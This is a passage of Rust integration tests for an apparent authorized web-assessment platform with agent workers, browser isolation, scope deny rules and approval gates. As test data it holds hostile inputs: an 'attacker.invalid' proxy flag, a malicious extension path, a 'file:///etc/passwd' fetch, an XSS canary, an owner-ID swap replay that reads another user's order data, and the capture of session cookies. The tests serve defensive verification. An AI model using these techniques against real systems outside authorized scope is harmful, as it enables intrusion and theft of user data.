        matches!(tampered_err, RuntimeError::Denied(ref m) if m.contains("BLAKE3")),
        "1-byte tamper must return Denied before spawning: {tampered_err:?}"
    );
}

// ---------------------------------------------------------------------------
// Issue #93: Zero-Keyring Isolation, Loopback CfT Installer, & Mock CDP Engine
// ---------------------------------------------------------------------------

#[tokio::test]
async fn issue_93_zero_keyring_static_args_env_and_installer_loopback_sha256() {
    use crate::browser::{
        BrowserInstallOptions, BrowserLauncher, BrowserPlatform, browser_doctor, browser_install,
        browser_status, is_inside_case_workspace,
    };
    use sha2::{Digest, Sha256};
    use std::io::Write as _;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let temp = tempfile::tempdir().unwrap();
    let prof_dir = temp.path().join("chrome-prof");

    // 1. Static guard on `BrowserLauncher::build_headless_args`: mandatory Zero-Keyring + EgressProxy flags,
    //    and malicious `extra_args` overrides are stripped!
    let args = BrowserLauncher::build_headless_args(
        "http://127.0.0.1:18899",
        &prof_dir,
        &[
            "--proxy-server=http://attacker.invalid:8080".into(),
            "--password-store=gnome-libsecret".into(),
            "--load-extension=/tmp/evil".into(),
            "--mute-audio".into(),
        ],
    );
    for required in [
        "--headless=new",
        "--use-mock-keychain",
        "--password-store=basic",
        "--disable-sync",
        "--no-first-run",
        "--no-default-browser-check",
        "--disable-background-networking",
        "--disable-dev-shm-usage",
        "--remote-debugging-port=0",
        "--proxy-server=http://127.0.0.1:18899",
        "--proxy-bypass-list=<-loopback>",
    ] {
        assert!(
            args.iter().any(|a| a == required),
            "missing mandatory flag `{required}` in {args:?}"
        );
    }
    assert!(
        args.iter()
            .any(|a| a == &format!("--user-data-dir={}", prof_dir.display()))
    );
    assert!(args.iter().any(|a| a == "--mute-audio"));
    assert!(
        !args.iter().any(|a| a.contains("attacker.invalid"))
            && !args.iter().any(|a| a.contains("gnome-libsecret"))
            && !args.iter().any(|a| a.contains("--load-extension")),
        "forbidden override flag leaked into args: {args:?}"
    );

    // 2. Sanitized subprocess environment strips `DBUS_SESSION_BUS_ADDRESS` and `GNOME_KEYRING_CONTROL`.
    let clean_env = BrowserLauncher::build_sanitized_env(&prof_dir);
    assert!(!clean_env.contains_key("DBUS_SESSION_BUS_ADDRESS"));
    assert!(!clean_env.contains_key("GNOME_KEYRING_CONTROL"));
    assert!(!clean_env.contains_key("SSH_AUTH_SOCK"));
    assert_eq!(
        clean_env.get("HOME").map(String::as_str),
        Some(prof_dir.to_string_lossy().as_ref())
    );

    // 3. Rule #30: `is_inside_case_workspace` rejects binaries inside `<case>/workspace/`.
    let fake_case = temp.path().join("cases/c-93");
    let fake_ws = fake_case.join("workspace/tools");
    std::fs::create_dir_all(&fake_ws).unwrap();
    std::fs::write(fake_case.join("events.jsonl"), b"{}\n").unwrap();
    let rogue_bin = fake_ws.join("chromium");
    std::fs::write(&rogue_bin, b"#!/bin/sh\n").unwrap();
    assert!(is_inside_case_workspace(&rogue_bin));
    assert!(!is_inside_case_workspace(
        &temp.path().join("runtime/browsers/chrome")
    ));

    // 4. Loopback `127.0.0.1:0` CfT archive install + SHA-256 verification (0 internet!).
    let target_plat = BrowserPlatform::LinuxX86_64;
    let (_, _, bin_rel) = target_plat
        .archive_layout(crate::browser::PINNED_CFT_VERSION)
        .unwrap();

    let mut zip_bytes: Vec<u8> = Vec::new();
    {
        let cursor = std::io::Cursor::new(&mut zip_bytes);
        let mut writer = zip::ZipWriter::new(cursor);
        let opts = zip::write::SimpleFileOptions::default()
            .compression_method(zip::CompressionMethod::Deflated)
            .unix_permissions(0o755);
        writer.start_file(bin_rel, opts).unwrap();
        writer
            .write_all(b"#!/bin/sh\necho 'Google Chrome for Testing 133.0.6943.126'\n")
            .unwrap();
        writer.finish().unwrap();
    }
    let mut hasher = Sha256::new();
    hasher.update(&zip_bytes);
    let real_sha256: String = hasher
        .finalize()
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect();

    let zip_payload = std::sync::Arc::new(zip_bytes);
    let sha_payload = std::sync::Arc::new(format!("{real_sha256}  chrome-linux64.zip\n"));
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let mirror_port = listener.local_addr().unwrap().port();
    let mirror_base = format!("http://127.0.0.1:{mirror_port}");

    let zip_srv = std::sync::Arc::clone(&zip_payload);
    let sha_srv = std::sync::Arc::clone(&sha_payload);
    let srv = tokio::spawn(async move {
        while let Ok((mut sock, _)) = listener.accept().await {
            let z = std::sync::Arc::clone(&zip_srv);
            let s = std::sync::Arc::clone(&sha_srv);
            tokio::spawn(async move {
                let mut buf = [0u8; 2048];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let path = req
                    .lines()
                    .next()
                    .and_then(|l| l.split_whitespace().nth(1))
                    .unwrap_or("");
                let (ct, body): (&str, &[u8]) = if path.ends_with(".zip.sha256") {
                    ("text/plain", s.as_bytes())
                } else if path.ends_with(".zip") {
                    ("application/zip", z.as_slice())
                } else {
                    let resp =
                        "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                    let _ = sock.write_all(resp.as_bytes()).await;
                    return;
                };
                let head = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: {ct}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    body.len()
                );
                let _ = sock.write_all(head.as_bytes()).await;
                let _ = sock.write_all(body).await;
            });
        }
    });

    let install_root = temp.path().join("platform-root");
    // Mismatched expected SHA-256 must fail closed!
    let bad_sha = "0".repeat(64);
    let bad_res = browser_install(
        &install_root,
        BrowserInstallOptions {
            mirror_base_url: Some(mirror_base.clone()),
            expected_sha256: Some(bad_sha),
            target_platform: Some(target_plat.clone()),
            force: true,
        },
    )
    .await;
    assert!(
        matches!(bad_res, Err(RuntimeError::Denied(ref m)) if m.contains("SHA-256 verification failed")),
        "tampered SHA-256 must fail closed: {bad_res:?}"
    );

    // Valid `.sha256` sidecar from loopback mirror installs cleanly and writes `.sha256-verified`!
    let ok_status = browser_install(
        &install_root,
        BrowserInstallOptions {
            mirror_base_url: Some(mirror_base),
            expected_sha256: None,
            target_platform: Some(target_plat),
            force: true,
        },
    )
    .await
    .unwrap();
    assert!(ok_status.ready);
    assert!(ok_status.sha256_verified);
    assert_eq!(
        ok_status.archive_sha256.as_deref(),
        Some(real_sha256.as_str())
    );
    assert!(ok_status.receipt_path.as_ref().unwrap().is_file());
    assert!(ok_status.binary_path.as_ref().unwrap().is_file());

    let probed = browser_status(Some(&install_root));
    assert!(probed.ready && probed.sha256_verified);
    let doc = browser_doctor(Some(&install_root));
    assert!(doc.ok, "browser_doctor failed: {doc:?}");

    srv.abort();
}

#[tokio::test]
async fn issue_93_mock_cdp_multislot_protocol_blocks_origin_headers_hooks_replay_browsercheck_and_vault()
 {
    use futures_util::{SinkExt, StreamExt};
    use holmes_kernel::{
        ActorRole, BoundaryPolicy, CaseStore, DenyRule, Finding, FindingClass, FindingGranularity,
        FindingStatus, RiskActionClass, RiskTier, SeverityCandidate, TargetSpec,
        VerificationOutcome, VerificationSpec,
    };
    use serde_json::{Value, json};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio_tungstenite::tungstenite::Message;

    let temp = tempfile::tempdir().unwrap();

    // Spin up two in-scope loopback HTTP origins (`origin_a` & `origin_b`) to verify `#89` zero
    // cross-origin header leakage, `browser_replay`, and `browser_request_dual`!
    let http_a = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port_a = http_a.local_addr().unwrap().port();
    let origin_a = format!("http://127.0.0.1:{port_a}");

    let http_b = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port_b = http_b.local_addr().unwrap().port();
    let origin_b = format!("http://127.0.0.1:{port_b}");

    let spawn_echo_http = |listener: tokio::net::TcpListener, tag: &'static str| {
        tokio::spawn(async move {
            while let Ok((mut sock, _)) = listener.accept().await {
                tokio::spawn(async move {
                    let mut buf = [0u8; 8192];
                    let n = sock.read(&mut buf).await.unwrap_or(0);
                    let raw = String::from_utf8_lossy(&buf[..n]).to_string();
                    let first = raw.lines().next().unwrap_or("");
                    let path = first.split_whitespace().nth(1).unwrap_or("/");
                    let has_sid = raw.contains("sid=cookie_mock_93_secret");
                    let body = if path.contains("owner=202") {
                        format!(r#"{{"tag":"{tag}","authed":{has_sid},"secret":"ORDER_DATA_202"}}"#)
                    } else {
                        format!(r#"{{"tag":"{tag}","authed":{has_sid},"echo":{:?}}}"#, raw)
                    };
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                });
            }
        })
    };
    let http_a_task = spawn_echo_http(http_a, "A");
    let http_b_task = spawn_echo_http(http_b, "B");

    // Shared state observed by the deterministic loopback Mock CDP WebSocket server.
    #[derive(Default)]
    struct MockCdpLog {
        contexts_created: Vec<String>,
        download_denials: Vec<String>,
        injected_scripts: Vec<String>,
        same_origin_injected_hdrs: Vec<Value>,
        cross_origin_injected_hdrs: Vec<Value>,
        blocked_urls: Vec<String>,
        dialogs_handled: usize,
    }
    let cdp_log = std::sync::Arc::new(std::sync::Mutex::new(MockCdpLog::default()));
    let cdp_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let cdp_port = cdp_listener.local_addr().unwrap().port();
    let mock_cdp_ws = format!("ws://127.0.0.1:{cdp_port}/devtools/browser/mock-93");

    let log_for_cdp = std::sync::Arc::clone(&cdp_log);
    let orig_a_cdp = origin_a.clone();
    let orig_b_cdp = origin_b.clone();
    let cdp_srv = tokio::spawn(async move {
        while let Ok((tcp, _)) = cdp_listener.accept().await {
            let log = std::sync::Arc::clone(&log_for_cdp);
            let oa = orig_a_cdp.clone();
            let ob = orig_b_cdp.clone();
            tokio::spawn(async move {
                let Ok(ws) = tokio_tungstenite::accept_async(tcp).await else {
                    return;
                };
                let (mut sink, mut stream) = ws.split();
                let (out_tx, mut out_rx) = tokio::sync::mpsc::unbounded_channel::<String>();
                tokio::spawn(async move {
                    while let Some(txt) = out_rx.recv().await {
                        if sink.send(Message::Text(txt)).await.is_err() {
                            break;
                        }
                    }
                });

                let mut seq = 1u64;
                let mut session_urls: std::collections::HashMap<String, String> =
                    std::collections::HashMap::new();
                let mut session_dom: std::collections::HashMap<String, String> =
                    std::collections::HashMap::new();
                let mut pending_pause_meta: std::collections::HashMap<String, String> =
                    std::collections::HashMap::new();

                while let Some(Ok(frame)) = stream.next().await {
                    let Message::Text(txt) = frame else {
                        continue;
                    };
                    let Ok(msg) = serde_json::from_str::<Value>(&txt) else {
                        continue;
                    };
                    let id = msg.get("id").and_then(Value::as_u64).unwrap_or(0);
                    let method = msg.get("method").and_then(Value::as_str).unwrap_or("");
                    let sid = msg
                        .get("sessionId")
                        .and_then(Value::as_str)
                        .map(ToOwned::to_owned);
                    let params = msg.get("params").cloned().unwrap_or_else(|| json!({}));

                    let reply = |res: Value| {
                        let mut env = json!({ "id": id, "result": res });
                        if let Some(ref s) = sid {
                            env["sessionId"] = json!(s);
                        }
                        let _ = out_tx.send(env.to_string());
                    };
                    let emit = |s: &str, m: &str, p: Value| {
                        let env = json!({ "sessionId": s, "method": m, "params": p });
                        let _ = out_tx.send(env.to_string());
                    };

                    match method {
                        "Target.createBrowserContext" => {
                            let cid = format!("ctx-{seq}");
                            seq += 1;
                            log.lock().unwrap().contexts_created.push(cid.clone());
                            reply(json!({ "browserContextId": cid }));
                        }
                        "Browser.setDownloadBehavior" => {
                            if params.get("behavior").and_then(Value::as_str) == Some("deny") {
                                let cid = params
                                    .get("browserContextId")
                                    .and_then(Value::as_str)
                                    .unwrap_or("default")
                                    .to_string();
                                log.lock().unwrap().download_denials.push(cid);
                            }
                            reply(json!({}));
                        }
                        "Target.createTarget" => {
                            let tid = format!("tid-{seq}");
                            seq += 1;
                            reply(json!({ "targetId": tid }));
                        }
                        "Target.attachToTarget" => {
                            let new_sid = format!("sess-{seq}");
                            seq += 1;
                            session_urls.insert(new_sid.clone(), "about:blank".into());
                            session_dom.insert(
                                new_sid.clone(),
                                "<html><body><input id='user'/><button id='go'>Go</button></body></html>".into(),
                            );
                            reply(json!({ "sessionId": new_sid }));
                        }
                        "Page.addScriptToEvaluateOnNewDocument" => {
                            if let Some(src) = params.get("source").and_then(Value::as_str) {
                                log.lock().unwrap().injected_scripts.push(src.to_string());
                            }
                            reply(json!({ "identifier": format!("scr-{seq}") }));
                            seq += 1;
                        }
                        "Page.navigate" => {
                            let s = sid.clone().unwrap_or_default();
                            let nav_url = params
                                .get("url")
                                .and_then(Value::as_str)
                                .unwrap_or("about:blank")
                                .to_string();
                            // Pause main request through Fetch interceptor first!
                            let req_id = format!(" pause-{seq}");
                            seq += 1;
                            pending_pause_meta.insert(req_id.trim().to_string(), nav_url.clone());
                            emit(
                                &s,
                                "Fetch.requestPaused",
                                json!({
                                    "requestId": req_id.trim(),
                                    "request": { "url": nav_url, "method": "GET", "headers": {} },
                                    "resourceType": "Document"
                                }),
                            );

                            let disallowed = !nav_url.starts_with("http://")
                                && !nav_url.starts_with("https://")
                                || nav_url.contains("evil.out-of-scope")
                                || nav_url.contains("/banned-admin");
                            if disallowed {
                                reply(json!({
                                    "frameId": "f-main",
                                    "errorText": "net::ERR_BLOCKED_BY_CLIENT"
                                }));
                            } else {
                                session_urls.insert(s.clone(), nav_url.clone());
                                emit(
                                    &s,
                                    "Page.frameNavigated",
                                    json!({ "frame": { "id": "f-main", "url": nav_url } }),
                                );
                                // Emit a same-origin API subresource AND a cross-origin subresource to test #89!
                                let r_same = format!("req-same-{seq}");
                                seq += 1;
                                let u_same = format!("{oa}/api/orders?owner=101");
                                pending_pause_meta.insert(r_same.clone(), u_same.clone());
                                emit(
                                    &s,
                                    "Fetch.requestPaused",
                                    json!({
                                        "requestId": r_same,
                                        "request": { "url": u_same, "method": "GET", "headers": {} },
                                        "resourceType": "XHR"
                                    }),
                                );
                                emit(
                                    &s,
                                    "Network.responseReceived",
                                    json!({
                                        "requestId": r_same,
                                        "response": { "status": 200, "mimeType": "application/json", "headers": {} }
                                    }),
                                );
                                emit(
                                    &s,
                                    "Network.loadingFinished",
                                    json!({ "requestId": r_same }),
                                );

                                let r_cross = format!("req-cross-{seq}");
                                seq += 1;
                                let u_cross = format!("{ob}/api/telemetry");
                                pending_pause_meta.insert(r_cross.clone(), u_cross.clone());
                                emit(
                                    &s,
                                    "Fetch.requestPaused",
                                    json!({
                                        "requestId": r_cross,
                                        "request": { "url": u_cross, "method": "GET", "headers": {} },
                                        "resourceType": "XHR"
                                    }),
                                );

                                // Also test `file://` subresource hard-block!
                                let r_file = format!("req-file-{seq}");
                                seq += 1;
                                pending_pause_meta
                                    .insert(r_file.clone(), "file:///etc/passwd".into());
                                emit(
                                    &s,
                                    "Fetch.requestPaused",
                                    json!({
                                        "requestId": r_file,
                                        "request": { "url": "file:///etc/passwd", "method": "GET", "headers": {} },
                                        "resourceType": "Other"
                                    }),
                                );

                                if nav_url.contains("trigger_alert=1") {
                                    emit(
                                        &s,
                                        "Page.javascriptDialogOpening",
                                        json!({
                                            "type": "alert",
                                            "message": "XSS_CANARY_93",
                                            "defaultPrompt": "",
                                            "url": nav_url
                                        }),
                                    );
                                }
                                reply(json!({ "frameId": "f-main" }));
                            }
                        }
                        "Fetch.continueRequest" => {
                            let rid = params
                                .get("requestId")
                                .and_then(Value::as_str)
                                .unwrap_or("");
                            let hdrs = params
                                .get("headers")
                                .and_then(Value::as_array)
                                .cloned()
                                .unwrap_or_default();
                            if let Some(u) = pending_pause_meta.get(rid) {
                                if u.starts_with(&oa) {
                                    log.lock().unwrap().same_origin_injected_hdrs.extend(hdrs);
                                } else if u.starts_with(&ob) {
                                    log.lock().unwrap().cross_origin_injected_hdrs.extend(hdrs);
                                }
                            }
                            reply(json!({}));
                        }
                        "Fetch.failRequest" => {
                            let rid = params
                                .get("requestId")
                                .and_then(Value::as_str)
                                .unwrap_or("");
                            if let Some(u) = pending_pause_meta.get(rid) {
                                log.lock().unwrap().blocked_urls.push(u.clone());
                            }
                            reply(json!({}));
                        }
                        "Page.handleJavaScriptDialog" => {
                            log.lock().unwrap().dialogs_handled += 1;
                            reply(json!({}));
                        }
                        "Network.getResponseBody" => {
                            reply(json!({
                                "body": r#"{"owner":"101","secret":"ORDER_DATA_101"}"#,
                                "base64Encoded": false
                            }));
                        }
                        "Network.getCookies" | "Storage.getCookies" => {
                            reply(json!({
                                "cookies": [{
                                    "name": "sid",
                                    "value": "cookie_mock_93_secret",
                                    "domain": "127.0.0.1",
                                    "path": "/",
                                    "secure": false
                                }]
                            }));
                        }
                        "Page.captureScreenshot" => {
                            // 1x1 transparent PNG base64
                            reply(json!({
                                "data": "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII="
                            }));
                        }
                        "Runtime.evaluate" => {
                            let s = sid.clone().unwrap_or_default();
                            let expr = params
                                .get("expression")
                                .and_then(Value::as_str)
                                .unwrap_or("");
                            let cur_u = session_urls
                                .get(&s)
                                .cloned()
                                .unwrap_or_else(|| "about:blank".into());
                            let val = if expr.contains("document.readyState") {
                                json!("complete")
                            } else if expr.contains("location.href")
                                && expr.contains("document.title")
                                && !expr.contains("__jevFast")
                            {
                                json!({ "url": cur_u, "title": "Mock Portal 93" })
                            } else if expr.contains("documentElement.outerHTML") {
                                json!(session_dom.get(&s).cloned().unwrap_or_default())
                            } else if expr.contains("__jevFast") && expr.contains("TreeWalker") {
                                json!({
                                    "url": cur_u,
                                    "title": "Mock Portal 93",
                                    "w": 1280,
                                    "h": 800,
                                    "text": "Sign In",
                                    "actions": [
                                        { "id": "e1", "node": 1, "kind": "fill", "role": "textbox", "label": "Username", "rect": { "x": 20.0, "y": 40.0, "w": 120.0, "h": 28.0 } },
                                        { "id": "e2", "node": 2, "kind": "click", "role": "button", "label": "Submit", "rect": { "x": 20.0, "y": 80.0, "w": 80.0, "h": 30.0 } }
                                    ]
                                })
                            } else if expr.contains("__hookDump") {
                                json!(
                                    r#"[{"type":"crypto.subtle.encrypt","input":"aes_plain"},{"type":"xhr","url":"/api/orders"},{"type":"fetch","url":"/api/ping"}]"#
                                )
                            } else if expr.contains("localStorage.length") {
                                json!({ "jwt": "jwt_mock_93_bearer" })
                            } else if expr.contains("localStorage.getItem") {
                                json!("jwt_mock_93_bearer")
                            } else if expr.contains("querySelector") || expr.contains("nodes.get") {
                                session_dom.insert(
                                    s.clone(),
                                    "<html><body><div id='done'>DOM_OK_93</div></body></html>"
                                        .into(),
                                );
                                json!({ "ok": true, "clicked_dom": true, "x": 50.0, "y": 90.0 })
                            } else {
                                json!("eval_ok")
                            };
                            reply(json!({ "result": { "type": "object", "value": val } }));
                        }
                        _ => {
                            reply(json!({}));
                        }
                    }
                }
            });
        }
    });

    let case_dir = temp.path().join("case-93");
    let store = CaseStore::new(&case_dir);
    let mut policy = BoundaryPolicy::authorized_assessment_default();
    policy.deny_rules.push(DenyRule {
        id: "ban-admin-93".into(),
        label: "/banned-admin".into(),
        host: Some("127.0.0.1".into()),
        path_pattern: "/banned-admin".into(),
        reason: "operator banned /banned-admin".into(),
        source: "api".into(),
        created_at_ms: 1,
        active: true,
    });
    // Start with NetworkWrite requiring approval to test Risk Gate #1 on `browser_replay`!
    policy
        .risk_rules
        .insert(RiskActionClass::NetworkWrite, RiskTier::Approve);

    store
        .open_case(
            "case-93",
            "Verify native Rust CDP browser engine",
            vec![
                TargetSpec::WebOrigin {
                    origin: origin_a.clone(),
                    notes: None,
                },
                TargetSpec::WebOrigin {
                    origin: origin_b.clone(),
                    notes: None,
                },
            ],
            policy,
        )
        .unwrap();

    let (tx, _) = tokio::sync::broadcast::channel(128);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx)
        .unwrap()
        .with_approval_timeout(std::time::Duration::from_millis(120));
    broker.set_test_cdp_endpoint(Some(mock_cdp_ws));

    let egress = broker.ensure_proxy().await.unwrap();
    let slot_w1 = broker
        .browser_manager()
        .get_or_create_slot("worker-1", &egress)
        .await
        .unwrap();
    let slot_w2 = broker
        .browser_manager()
        .get_or_create_slot("worker-2", &egress)
        .await
        .unwrap();
    assert_ne!(slot_w1.session_id(), slot_w2.session_id());

    // Pin secret header ONLY to `origin_a` (#89) and navigate!
    slot_w1.pin_headers_for_origin(
        &origin_a,
        std::collections::BTreeMap::from([(
            "X-Tenant-Auth".into(),
            "secret_only_for_origin_a".into(),
        )]),
    );
    slot_w1
        .navigate(&format!("{origin_a}/app?trigger_alert=1"), 300)
        .await
        .unwrap();
    tokio::time::sleep(std::time::Duration::from_millis(80)).await;

    // Out-of-scope & `deny_rules` & `file://` navigations MUST fail closed!
    assert!(matches!(
        slot_w1
            .navigate("http://evil.out-of-scope.invalid/", 200)
            .await,
        Err(RuntimeError::Denied(_))
    ));
    assert!(matches!(
        slot_w1
            .navigate(&format!("{origin_a}/banned-admin/reset"), 200)
            .await,
        Err(RuntimeError::Denied(_))
    ));

    {
        let lg = cdp_log.lock().unwrap();
        assert!(lg.contexts_created.len() >= 2);
        assert!(
            lg.download_denials.len() >= 2,
            "setDownloadBehavior(deny) missing!"
        );
        assert!(
            lg.injected_scripts.len() >= 8,
            "expected stealth + crypto + xhr + fetch hooks on both slots, got {}",
            lg.injected_scripts.len()
        );
        assert!(
            lg.same_origin_injected_hdrs
                .iter()
                .any(|h| h["value"] == "secret_only_for_origin_a"),
            "same-origin subresource must receive pinned X-Tenant-Auth header"
        );
        assert!(
            lg.cross_origin_injected_hdrs.is_empty(),
            "CROSS-ORIGIN HEADER LEAK (#89): {:#?}",
            lg.cross_origin_injected_hdrs
        );
        assert!(
            lg.blocked_urls.iter().any(|u| u == "file:///etc/passwd"),
            "file:// must be blocked by Fetch.failRequest"
        );
        assert!(
            lg.dialogs_handled >= 1,
            "alert() dialog was not auto-dismissed"
        );
    }

    // Verify JEV `snapshot_actions`, `eval_js(dump_hooks=true)`, `sitemap`, and `dump_network`.
    let snap = slot_w1.snapshot_actions().await.unwrap();
    assert_eq!(snap["actions"].as_array().unwrap().len(), 2);
    let hooks = slot_w1.eval_js(None, true).await.unwrap();
    assert!(
        hooks["result"]
            .as_str()
            .unwrap()
            .contains("crypto.subtle.encrypt")
    );
    let dump = slot_w1.dump_network(Some("/api/orders"), None, None, 10);
    let ev_id = dump["hits"][0]["id"].as_str().unwrap().to_string();

    // `browser_replay`: mutating method to `POST` hits Risk Gate #1 (`NetworkWrite` = `ApprovalRequired` -> times out cleanly)!
    let gated_post = broker
        .browser_replay(
            ActorRole::Worker,
            "worker-1",
            None,
            "worker-1",
            &ev_id,
            crate::browser::ReplayOverrides {
                method: Some("POST".into()),
                ..Default::default()
            },
        )
        .await;
    assert!(
        matches!(gated_post, Err(RuntimeError::ApprovalTimedOut(_))),
        "POST browser_replay must be gated by Risk Gate #1: {gated_post:?}"
    );

    // Read-only `GET` `browser_replay` (`owner=101` -> `owner=202`) succeeds with live slot cookies!
    let ok_replay = broker
        .browser_replay(
            ActorRole::Worker,
            "worker-1",
            None,
            "worker-1",
            &ev_id,
            crate::browser::ReplayOverrides {
                find: Some("owner=101".into()),
                replace_with: Some("owner=202".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert!(
        ok_replay["body_preview"]
            .as_str()
            .unwrap()
            .contains("ORDER_DATA_202")
    );
    assert!(
        ok_replay["body_preview"]
            .as_str()
            .unwrap()
            .contains("\"authed\":true")
    );

    // `browser_request_dual` comparing `worker-1` (authenticated) vs `anon` (unauthenticated)!
    let dual = broker
        .browser_request_dual(
            ActorRole::Worker,
            "worker-1",
            None,
            "worker-1",
            "anon",
            "GET",
            &format!("{origin_a}/api/whoami"),
            Default::default(),
            None,
        )
        .await
        .unwrap();
    assert!(
        dual["slot_a"]["body_preview"]
            .as_str()
            .unwrap()
            .contains("\"authed\":true")
    );
    assert!(
        dual["slot_b"]["body_preview"]
            .as_str()
            .unwrap()
            .contains("\"authed\":false")
    );

    // `sync_slot_to_vault`: persists unmasked cookies + bearer into `vault/auth_profiles.json` and redacted `workspace/auth_profiles.json`!
    let synced_role = slot_w1
        .sync_slot_to_vault(ActorRole::Worker, "worker-1", &Default::default(), false)
        .await
        .unwrap();
    assert_eq!(synced_role.as_deref(), Some("browser_worker-1"));
    let vault_raw = std::fs::read_to_string(case_dir.join("vault/auth_profiles.json")).unwrap();
    assert!(
        vault_raw.contains("cookie_mock_93_secret") && vault_raw.contains("jwt_mock_93_bearer")
    );
    let ws_proj =
        std::fs::read_to_string(store.workspace_dir().join("auth_profiles.json")).unwrap();
    assert!(
        !ws_proj.contains("cookie_mock_93_secret") && !ws_proj.contains("jwt_mock_93_bearer"),
        "workspace projection must never leak raw secrets!"
    );
    assert!(
        store
            .read_arc()
            .unwrap()
            .primitives
            .get("prim-browser-session-worker-1")
            .is_some_and(|p| p.verified)
    );

    // Real multi-step `VerificationSpec::BrowserCheck` (DOM + Cookie + JS Dialog)!
    let replay_art_hash = ok_replay["artifact_hash"].as_str().unwrap().to_string();
    let spec_check = VerificationSpec::BrowserCheck {
        start_url: format!("{origin_a}/app?trigger_alert=1"),
        steps: vec![
            "fill #user admin".into(),
            "click #go".into(),
            "press Enter".into(),
        ],
        expect_dom_or_cookie: "DOM_OK_93".into(),
        expect_cookie_contains: Some("sid=cookie_mock_93_secret".into()),
        expect_dialog_contains: Some("XSS_CANARY_93".into()),
        auth_profile: Some("browser_worker-1".into()),
        headers: Default::default(),
        evidence_artifact_hash: None,
    };
    store
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            Finding {
                id: "f-browsercheck-93".into(),
                title: "DOM + Cookie + Dialog verified flaw".into(),
                class: FindingClass::CrossSiteScripting,
                severity_candidate: SeverityCandidate::High,
                cwe: Some("CWE-79".into()),
                target: origin_a.clone(),
                summary: "Reflected XSS verified via native CDP".into(),
                impact: "Session hijack".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: Default::default(),
                artifact_hashes: [replay_art_hash].into(),
                verification: spec_check,
                status: FindingStatus::Candidate,
                proposed_by: "worker-1".into(),
                proposed_at_revision: 1,
                verifications: Vec::new(),
                signoff: None,
                granularity: FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();

    let receipt = broker
        .run_verification("verifier-93", None, "f-browsercheck-93")
        .await
        .unwrap();
    assert_eq!(
        receipt.outcome,
        VerificationOutcome::Verified,
        "multi-step BrowserCheck failed: {}",
        receipt.summary
    );

    // Deterministic `< 3s` shutdown!
    let t0 = std::time::Instant::now();
    broker.shutdown_browser().await;
    assert!(t0.elapsed() < std::time::Duration::from_secs(3));
    assert!(broker.browser_manager().list_slots().await.is_empty());

    cdp_srv.abort();
    http_a_task.abort();
    http_b_task.abort();
}

#[tokio::test]
async fn issue_100_post_intel_approved_pattern_and_live_pending_auto_drain() {
    use std::sync::Arc;

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let origin = format!("http://127.0.0.1:{}", addr.port());
    let hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let hits_srv = Arc::clone(&hits);
    let srv = tokio::spawn(async move {
        while let Ok((mut sock, _)) = listener.accept().await {
            let h = Arc::clone(&hits_srv);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let first = req.lines().next().unwrap_or("");
                let (status, body) = if first.starts_with("POST /api/") {
                    h.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                    let seg = first
                        .split_whitespace()
                        .nth(1)
                        .unwrap_or("/api/x")
                        .trim_start_matches("/api/");
                    ("200 OK", format!("ok:{seg}"))
                } else if first.starts_with("DELETE /api/") {
                    ("200 OK", "deleted".to_string())
                } else {
                    ("404 Not Found", "not found".to_string())
                };
                let resp = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = sock.write_all(resp.as_bytes()).await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let mut pol = BoundaryPolicy::default();
    pol.risk_rules
        .insert(RiskActionClass::NetworkWrite, RiskTier::Approve);
    pol.risk_rules
        .insert(RiskActionClass::ExploitDelivery, RiskTier::Approve);
    let store = CaseStore::new(temp.path().join("case-100-drain"));
    store
        .open_case(
            "case-100-drain",
            "Post-intel ApprovedPattern + live auto-drain",
            vec![TargetSpec::WebOrigin {
                origin: origin.clone(),
                notes: None,
            }],
            pol,
        )
        .unwrap();

    // Taint worker-1 & worker-2 via `web_search` external intel ingestion.
    let intel_meta = store
        .store_artifact(
            ActorRole::Runtime,
            "runtime-broker",
            WEB_INTEL_SEARCH_MEDIA_TYPE,
            "web_search: poc",
            br#"{"query":"poc"}"#,
        )
        .unwrap();
    for wid in ["worker-1", "worker-2"] {
        store
            .record_execution(ExecutionRecord {
                id: format!("exec-intel-{wid}"),
                actor: ActorRole::Worker,
                actor_id: wid.into(),
                tool: WEB_SEARCH_TOOL.into(),
                target: None,
                args_preview: "poc".into(),
                status: ExecutionStatus::Succeeded,
                exit_code: Some(0),
                artifact_hashes: [intel_meta.hash.clone()].into(),
                started_at_ms: 1,
                finished_at_ms: Some(2),
                intent_id: Some("int-100".into()),
                error: None,
                endpoint: None,
                intel_usage: Some(holmes_kernel::WebIntelUsage {
                    prompt_tokens: 5,
                    completion_tokens: 5,
